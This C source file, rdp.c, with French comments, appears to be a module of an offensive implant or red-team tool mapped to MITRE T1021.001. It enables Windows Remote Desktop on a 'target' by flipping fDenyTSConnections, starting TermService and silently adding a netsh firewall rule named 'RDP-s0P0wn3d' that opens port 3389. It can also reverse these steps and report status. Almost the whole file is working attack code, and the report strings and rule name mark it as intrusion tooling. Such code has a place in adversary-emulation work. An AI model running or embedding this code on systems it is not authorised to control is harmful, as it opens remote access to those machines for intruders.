/*
 * rdp.c — Activation / désactivation du service Remote Desktop
 *
 * MITRE ATT&CK :
 *   T1021.001 — Remote Services: Remote Desktop Protocol
 *
 * Trois actions :
 *   1. Registry : fDenyTSConnections (0 = autorisé, 1 = refusé)
 *   2. Service  : TermService (démarrage / arrêt)
 *   3. Firewall : port TCP 3389 (netsh)
 *
 * Nécessite des privilèges administrateur (HKLM + SCM).
 */

#ifdef _WIN32

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "rdp.h"

#define RDP_REG_PATH  "SYSTEM\\CurrentControlSet\\Control\\Terminal Server"
#define RDP_REG_VALUE "fDenyTSConnections"
#define RDP_SERVICE   "TermService"
#define RDP_BUF_SIZE  1024

/* ================================================================== */
/* Helpers                                                             */
/* ================================================================== */

static int rdp_set_registry(DWORD deny) {
    HKEY hkey;
    LONG rc;

    rc = RegOpenKeyExA(HKEY_LOCAL_MACHINE, RDP_REG_PATH, 0,
                       KEY_SET_VALUE, &hkey);
    if (rc != ERROR_SUCCESS)
        return -1;
    rc = RegSetValueExA(hkey, RDP_REG_VALUE, 0, REG_DWORD,
                        (const BYTE *)&deny, sizeof(deny));
    RegCloseKey(hkey);
    return (rc == ERROR_SUCCESS) ? 0 : -2;
}

static int rdp_query_registry(DWORD *out_deny) {
    HKEY hkey;
    DWORD size = sizeof(*out_deny);
    LONG rc;

    *out_deny = 1;
    rc = RegOpenKeyExA(HKEY_LOCAL_MACHINE, RDP_REG_PATH, 0,
                       KEY_READ, &hkey);
    if (rc != ERROR_SUCCESS)
        return -1;
    rc = RegQueryValueExA(hkey, RDP_REG_VALUE, NULL, NULL,
                          (BYTE *)out_deny, &size);
    RegCloseKey(hkey);
    return (rc == ERROR_SUCCESS) ? 0 : -2;
}

static int rdp_control_service(int start) {
    SC_HANDLE scm;
    SC_HANDLE svc;
    DWORD access;
    int rc = 0;

    scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm)
        return -1;

    access = start
                 ? (SERVICE_START | SERVICE_QUERY_STATUS)
                 : (SERVICE_STOP | SERVICE_QUERY_STATUS);
    svc = OpenServiceA(scm, RDP_SERVICE, access);
    if (!svc) {
        CloseServiceHandle(scm);
        return -2;
    }

    if (start) {
        if (!StartServiceA(svc, 0, NULL)) {
            DWORD err = GetLastError();
            if (err != ERROR_SERVICE_ALREADY_RUNNING)
                rc = -3;
        }
    } else {
        SERVICE_STATUS ss;
        if (!ControlService(svc, SERVICE_CONTROL_STOP, &ss)) {
            DWORD err = GetLastError();
            if (err != ERROR_SERVICE_NOT_ACTIVE)
                rc = -3;
        }
    }

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return rc;
}

static const char *rdp_query_service(void) {
    SC_HANDLE scm;
    SC_HANDLE svc;
    SERVICE_STATUS ss;
    const char *state = "UNKNOWN";

    scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm)
        return "SCM_ERROR";

    svc = OpenServiceA(scm, RDP_SERVICE, SERVICE_QUERY_STATUS);
    if (!svc) {
        CloseServiceHandle(scm);
        return "ACCESS_DENIED";
    }

    if (QueryServiceStatus(svc, &ss)) {
        switch (ss.dwCurrentState) {
        case SERVICE_RUNNING:
            state = "RUNNING";
            break;
        case SERVICE_STOPPED:
            state = "STOPPED";
            break;
        case SERVICE_START_PENDING:
            state = "STARTING";
            break;
        case SERVICE_STOP_PENDING:
            state = "STOPPING";
            break;
        default:
            state = "OTHER";
            break;
        }
    }

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return state;
}

static int rdp_firewall(int enable) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    char cmd[512];
    DWORD exit_code = 1;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    ZeroMemory(&pi, sizeof(pi));

    if (enable) {
        snprintf(cmd, sizeof(cmd),
                 "netsh advfirewall firewall add rule "
                 "name=\"RDP-s0P0wn3d\" dir=in action=allow "
                 "protocol=TCP localport=3389 enable=yes");
    } else {
        snprintf(cmd, sizeof(cmd),
                 "netsh advfirewall firewall delete rule "
                 "name=\"RDP-s0P0wn3d\"");
    }

    if (!CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
        return -1;

    WaitForSingleObject(pi.hProcess, 10000);
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return (exit_code == 0) ? 0 : -2;
}

/* ================================================================== */
/* API publique                                                        */
/* ================================================================== */

char *rdp_enable(void) {
    char *report = (char *)malloc(RDP_BUF_SIZE);
    int pos = 0;
    int max = RDP_BUF_SIZE - 1;

    if (!report)
        return NULL;

    pos += snprintf(report + pos, max - pos,
                    "[rdp] enable — MITRE T1021.001\r\n");

    int rc_reg = rdp_set_registry(0);
    if (rc_reg == 0)
        pos += snprintf(report + pos, max - pos,
                        "  [+] registry: fDenyTSConnections = 0 (allow)\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "  [-] registry: failed (error %d — need admin?)\r\n",
                        rc_reg);

    int rc_svc = rdp_control_service(1);
    if (rc_svc == 0)
        pos += snprintf(report + pos, max - pos,
                        "  [+] service: TermService started\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "  [-] service: start failed (error %d)\r\n", rc_svc);

    int rc_fw = rdp_firewall(1);
    if (rc_fw == 0)
        pos += snprintf(report + pos, max - pos,
                        "  [+] firewall: TCP 3389 inbound allowed\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "  [-] firewall: netsh failed (error %d)\r\n", rc_fw);

    if (rc_reg == 0 && rc_svc == 0)
        pos += snprintf(report + pos, max - pos,
                        "[rdp] RDP is now ENABLED on this target\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "[rdp] partial failure — check errors above\r\n");

    report[pos] = '\0';
    return report;
}

char *rdp_disable(void) {
    char *report = (char *)malloc(RDP_BUF_SIZE);
    int pos = 0;
    int max = RDP_BUF_SIZE - 1;

    if (!report)
        return NULL;

    pos += snprintf(report + pos, max - pos,
                    "[rdp] disable — MITRE T1021.001\r\n");

    int rc_reg = rdp_set_registry(1);
    if (rc_reg == 0)
        pos += snprintf(report + pos, max - pos,
                        "  [+] registry: fDenyTSConnections = 1 (deny)\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "  [-] registry: failed (error %d — need admin?)\r\n",
                        rc_reg);

    int rc_svc = rdp_control_service(0);
    if (rc_svc == 0)
        pos += snprintf(report + pos, max - pos,
                        "  [+] service: TermService stopped\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "  [-] service: stop failed (error %d)\r\n", rc_svc);

    int rc_fw = rdp_firewall(0);
    if (rc_fw == 0)
        pos += snprintf(report + pos, max - pos,
                        "  [+] firewall: rule removed\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "  [-] firewall: netsh failed (error %d)\r\n", rc_fw);

    if (rc_reg == 0 && rc_svc == 0)
        pos += snprintf(report + pos, max - pos,
                        "[rdp] RDP is now DISABLED on this target\r\n");
    else
        pos += snprintf(report + pos, max - pos,
                        "[rdp] partial failure — check errors above\r\n");

    report[pos] = '\0';
    return report;
}

char *rdp_status(void) {
    char *report = (char *)malloc(RDP_BUF_SIZE);
    int pos = 0;
    int max = RDP_BUF_SIZE - 1;
    DWORD deny = 1;

    if (!report)
        return NULL;

    pos += snprintf(report + pos, max - pos,
                    "[rdp] status — MITRE T1021.001\r\n");

    int rc = rdp_query_registry(&deny);
    if (rc == 0)
        pos += snprintf(report + pos, max - pos,
                        "  registry: %s (fDenyTSConnections = %lu)\r\n",
                        deny == 0 ? "ENABLED" : "DISABLED",
                        (unsigned long)deny);
    else
        pos += snprintf(report + pos, max - pos,
                        "  registry: cannot read (error %d)\r\n", rc);

    const char *svc_state = rdp_query_service();
    pos += snprintf(report + pos, max - pos,
                    "  service:  %s (TermService)\r\n", svc_state);

    report[pos] = '\0';
    return report;
}

#else /* !_WIN32 */

#include <stdlib.h>
#include <string.h>

#include "rdp.h"

static char *not_supported(void) {
    const char *msg = "[rdp] not supported on this platform\r\n";
    char *out = malloc(strlen(msg) + 1);
    if (out)
        strcpy(out, msg);
    return out;
}

char *rdp_enable(void) { return not_supported(); }
char *rdp_disable(void) { return not_supported(); }
char *rdp_status(void) { return not_supported(); }

#endif
